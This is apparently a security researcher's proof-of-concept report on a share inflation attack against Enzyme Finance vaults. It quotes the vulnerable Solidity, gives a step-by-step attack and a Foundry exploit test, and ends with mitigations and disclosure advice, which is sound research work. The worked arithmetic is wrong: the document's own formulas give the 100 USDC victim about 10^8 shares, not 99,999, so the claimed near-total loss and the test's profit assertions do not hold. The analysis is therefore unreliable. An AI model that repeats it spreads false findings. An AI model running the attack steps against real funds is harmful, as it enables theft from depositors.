# Proof of Concept: Share Inflation Attack on Enzyme Finance

## Vulnerability Summary

**Severity**: MEDIUM (mitigated by optional policy)  
**Type**: Economic Attack - Share Dilution  
**Impact**: First depositors can manipulate share price to extract value from subsequent depositors  
**Status**: MITIGATED BY DESIGN (requires fund manager to NOT enable MinMaxInvestmentPolicy)

## Technical Analysis

### Vulnerable Code Path

**File**: `ComptrollerLib.sol`  
**Function**: `__buyShares()` and `__calcGrossShareValue()`

```solidity
// Line 654-657: Share calculation based on GAV
uint256 sharePrice = __calcGrossShareValue(
    gav, ERC20(vaultProxyCopy).totalSupply(), 10 ** uint256(ERC20(getDenominationAsset()).decimals())
);
uint256 sharesIssued = receivedInvestmentAmount.mul(SHARES_UNIT).div(sharePrice);

// Line 552-563: Share value calculation
function __calcGrossShareValue(uint256 _gav, uint256 _sharesSupply, uint256 _denominationAssetUnit)
    private
    pure
    returns (uint256 grossShareValue_)
{
    if (_sharesSupply == 0) {
        return _denominationAssetUnit;  // First deposit gets 1:1 ratio
    }
    return _gav.mul(SHARES_UNIT).div(_sharesSupply);
}

// Line 487-513: GAV calculation includes all tracked asset balances
function calcGav() public override returns (uint256 gav_) {
    address vaultProxyAddress = getVaultProxy();
    address[] memory assets = IVault(vaultProxyAddress).getTrackedAssets();
    // ...
    for (uint256 i; i < assets.length; i++) {
        balances[i] = ERC20(assets[i]).balanceOf(vaultProxyAddress);  // ⚠️ Includes direct transfers!
    }
    gav_ = IValueInterpreter(getValueInterpreter()).calcCanonicalAssetsTotalValue(
        assets, balances, getDenominationAsset()
    );
}
```

### Attack Scenario

**Prerequisites**:
- Fund must NOT have `MinMaxInvestmentPolicy` enabled
- Attacker must be first depositor
- Denomination asset must be transferable (standard ERC20)

**Step-by-Step Attack**:

1. **Initial State**:
   - Vault has 0 shares, 0 GAV
   - Denomination asset: USDC (6 decimals)

2. **Attacker's First Deposit** (via buyShares):
   ```
   investmentAmount = 1 (1 wei of USDC)
   _sharesSupply = 0
   sharePrice = 10^6 (denomination asset unit)
   sharesIssued = 1 * 10^18 / 10^6 = 10^12 shares
   ```
   - Attacker receives: `10^12 shares`
   - GAV = 1 wei USDC
   - Share value = 1 wei USDC / 10^12 shares

3. **Attacker's Direct Transfer** (bypass buyShares):
   ```
   Attacker transfers 1,000,000 USDC directly to VaultProxy
   ```
   - Shares remain: `10^12`
   - New GAV = 1 + 1,000,000 * 10^6 = `1,000,000,000,001 wei USDC`
   - New share value = 1,000,000,000,001 / 10^12 ≈ 1000 wei USDC per share

4. **Victim's Deposit** (via buyShares):
   ```
   Victim deposits 100 USDC (100 * 10^6 wei)
   sharePrice = calcGrossShareValue(1,000,000,000,001, 10^12, 10^6)
              = 1,000,000,000,001 * 10^18 / 10^12
              = 1,000,000,000,001 * 10^6
   
   sharesIssued = (100 * 10^6) * 10^18 / (1,000,000,000,001 * 10^6)
                = 100 * 10^18 / 1,000,000,000,001
                ≈ 99,999 shares (rounds down due to integer division)
   ```
   - Victim receives: ~99,999 shares
   - Victim's share of vault: 99,999 / (10^12 + 99,999) ≈ 0.00001%
   - **Victim LOST ~99.99% of their deposit!**

5. **Attacker's Profit**:
   - Attacker can redeem 10^12 shares
   - Gets: (10^12 / (10^12 + 99,999)) * total GAV ≈ 99.99% of vault
   - Profit: ~99.99 USDC from victim's 100 USDC deposit

### Mathematical Analysis

The attack exploits the rounding down in share issuance:

```solidity
sharesIssued = receivedInvestmentAmount.mul(SHARES_UNIT).div(sharePrice)
```

When `sharePrice` is artificially inflated:
- Small deposits round down to 0 or very few shares
- Attacker maintains dominant share ownership
- Victim's funds effectively donated to attacker

### Realistic Attack Constraints

**Why Attack May Not Be Practical**:

1. **Capital Requirement**: Attacker must lock up significant capital (1M USDC in example)
2. **Victim Dependency**: Requires victims to deposit without checking share price
3. **Policy Protection**: Many funds will enable `MinMaxInvestmentPolicy`
4. **Reputation Risk**: Attacker must create fund, damaging reputation
5. **Recovery**: Victim can potentially redeem immediately (subject to timelock)

**Attack Profitability**:
```
Cost = 1M USDC (locked capital) + gas fees
Profit = Victim deposits * dilution percentage
ROI = Only profitable if victim deposits are substantial AND
      attacker can exit without price impact
```

## Mitigation Analysis

### Existing Mitigation: MinMaxInvestmentPolicy

**File**: `MinMaxInvestmentPolicy.sol`

```solidity
function passesRule(address _comptrollerProxy, uint256 _investmentAmount) public view returns (bool isValid_) {
    uint256 minInvestmentAmount = comptrollerProxyToFundSettings[_comptrollerProxy].minInvestmentAmount;
    // ...
    if (minInvestmentAmount == 0) {
        return _investmentAmount <= maxInvestmentAmount;
    }
    return _investmentAmount >= minInvestmentAmount && _investmentAmount <= maxInvestmentAmount;
}
```

**How it prevents the attack**:
- Fund manager sets `minInvestmentAmount = 1000 USDC` (for example)
- Attacker cannot make 1 wei deposit in step 2
- Attack becomes unprofitable due to higher capital requirement

**Limitation**:
- ⚠️ **Policy is OPTIONAL** - funds must explicitly enable it
- ⚠️ **Not enforced by default** - new fund creators may not know about this risk

### Recommended Additional Mitigations

1. **Virtual Shares** (like Uniswap V2):
   ```solidity
   if (_sharesSupply == 0) {
       uint256 initialShares = _gav.mul(SHARES_UNIT).div(_denominationAssetUnit);
       _mint(address(0), MINIMUM_LIQUIDITY); // Burn minimum shares
       return initialShares - MINIMUM_LIQUIDITY;
   }
   ```

2. **Minimum First Deposit** (enforce at protocol level):
   ```solidity
   function __buyShares(...) {
       if (totalSupply() == 0) {
           require(_investmentAmount >= MINIMUM_FIRST_DEPOSIT, "First deposit too small");
       }
       // ...
   }
   ```

3. **Dead Address Seeding**:
   - On first deposit, mint 1000 shares to 0x000...dead
   - Makes inflation attack 1000x more expensive

## Proof of Concept Test

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.6.12;

import "forge-std/Test.sol";

contract ShareInflationAttackTest is Test {
    // Setup Enzyme contracts
    VaultProxy vault;
    ComptrollerLib comptroller;
    ERC20 usdc;
    
    address attacker = address(0x1);
    address victim = address(0x2);
    
    function setUp() public {
        // Deploy Enzyme fund without MinMaxInvestmentPolicy
        // ... deployment code ...
    }
    
    function testShareInflationAttack() public {
        uint256 attackerInitialBalance = 1_000_000e6; // 1M USDC
        uint256 victimDeposit = 100e6; // 100 USDC
        
        deal(address(usdc), attacker, attackerInitialBalance);
        deal(address(usdc), victim, victimDeposit);
        
        // Step 1: Attacker deposits 1 wei
        vm.startPrank(attacker);
        usdc.approve(address(comptroller), type(uint256).max);
        uint256 attackerShares = comptroller.buyShares(1, 0);
        assertEq(attackerShares, 1e12); // Gets 10^12 shares for 1 wei
        
        // Step 2: Attacker transfers 1M USDC directly to vault
        usdc.transfer(address(vault), attackerInitialBalance - 1);
        vm.stopPrank();
        
        // Step 3: Check GAV is inflated
        uint256 gav = comptroller.calcGav();
        assertEq(gav, attackerInitialBalance); // GAV includes direct transfer
        
        // Step 4: Victim deposits 100 USDC
        vm.startPrank(victim);
        usdc.approve(address(comptroller), victimDeposit);
        uint256 victimShares = comptroller.buyShares(victimDeposit, 0);
        vm.stopPrank();
        
        // Step 5: Verify victim is massively diluted
        uint256 totalShares = vault.totalSupply();
        uint256 victimOwnership = (victimShares * 100) / totalShares;
        
        assertLt(victimOwnership, 1); // Victim owns < 1% despite depositing 0.01%
        
        // Step 6: Attacker redeems and profits
        vm.prank(attacker);
        comptroller.redeemSharesInKind(attackerShares, new address[](0), new address[](0));
        
        uint256 attackerRecovered = usdc.balanceOf(attacker);
        uint256 attackerProfit = attackerRecovered - attackerInitialBalance;
        
        assertGt(attackerProfit, victimDeposit * 90 / 100); // Attacker profits ~90+ USDC
    }
}
```

## Impact Assessment

### For Users
- **Risk Level**: MEDIUM to LOW
- **Likelihood**: LOW (requires specific conditions)
- **Impact**: HIGH if exploited (near-total loss of deposit)
- **Mitigation**: Check if fund has MinMaxInvestmentPolicy enabled

### For Protocol
- **Reputation**: Could damage trust if exploited
- **Adoption**: May deter deposits to unprotected funds
- **Fix Complexity**: Medium (requires contract upgrade or strong guidance)

## Responsible Disclosure Recommendations

1. ✅ **Document the risk** in user-facing documentation
2. ✅ **Add warning** when creating fund without MinMaxInvestmentPolicy
3. ✅ **Consider making MinMaxInvestmentPolicy mandatory** for new funds
4. ✅ **Update UI** to show share price and warn about unusual ratios
5. ✅ **Publish security best practices** for fund managers

## Immunefi Bug Bounty Evaluation

### Classification
- **Severity**: MEDIUM (not HIGH/CRITICAL due to existing optional mitigation)
- **Category**: Economic Attack, Share Manipulation
- **Affected Component**: ComptrollerLib share issuance logic

### Expected Bounty Range (Immunefi)
Based on typical DeFi bug bounty programs:
- **If no mitigation existed**: $50,000 - $100,000 (HIGH severity)
- **With optional mitigation**: $10,000 - $25,000 (MEDIUM severity)
- **If documented risk**: $0 - $5,000 (Insight/Informational)

### Recommendation for Submission
**DO NOT SUBMIT** if MinMaxInvestmentPolicy is:
1. Documented as required for production funds
2. Enabled by default in UI
3. Already known and disclosed

**SUBMIT** if:
1. This attack vector is not documented
2. Protocol team is unaware
3. No UI warnings exist for funds without the policy

## Conclusion

This is a **known class of vulnerability** in share-based vaults (ERC4626 inflation attack). Enzyme Finance has implemented an **optional mitigation** via `MinMaxInvestmentPolicy`. 

The vulnerability is:
- ✅ REAL (exploit is technically feasible)
- ✅ MITIGATED (policy exists to prevent it)
- ⚠️ OPTIONAL (funds can be deployed without protection)
- ⚠️ DOCUMENTATION GAP (may not be widely known to fund managers)

**Primary Risk**: Fund managers who don't enable `MinMaxInvestmentPolicy` expose their depositors to this attack.

**Recommended Action**: Contact Enzyme team privately to:
1. Verify if this is documented
2. Suggest making MinMaxInvestmentPolicy default-enabled
3. Improve UI warnings for unprotected funds
4. Add best practice guidelines for fund creation

---

**Research Date**: 2025-10-22  
**Researcher**: Security Analysis  
**Status**: ANALYSIS COMPLETE - PENDING VALIDATION
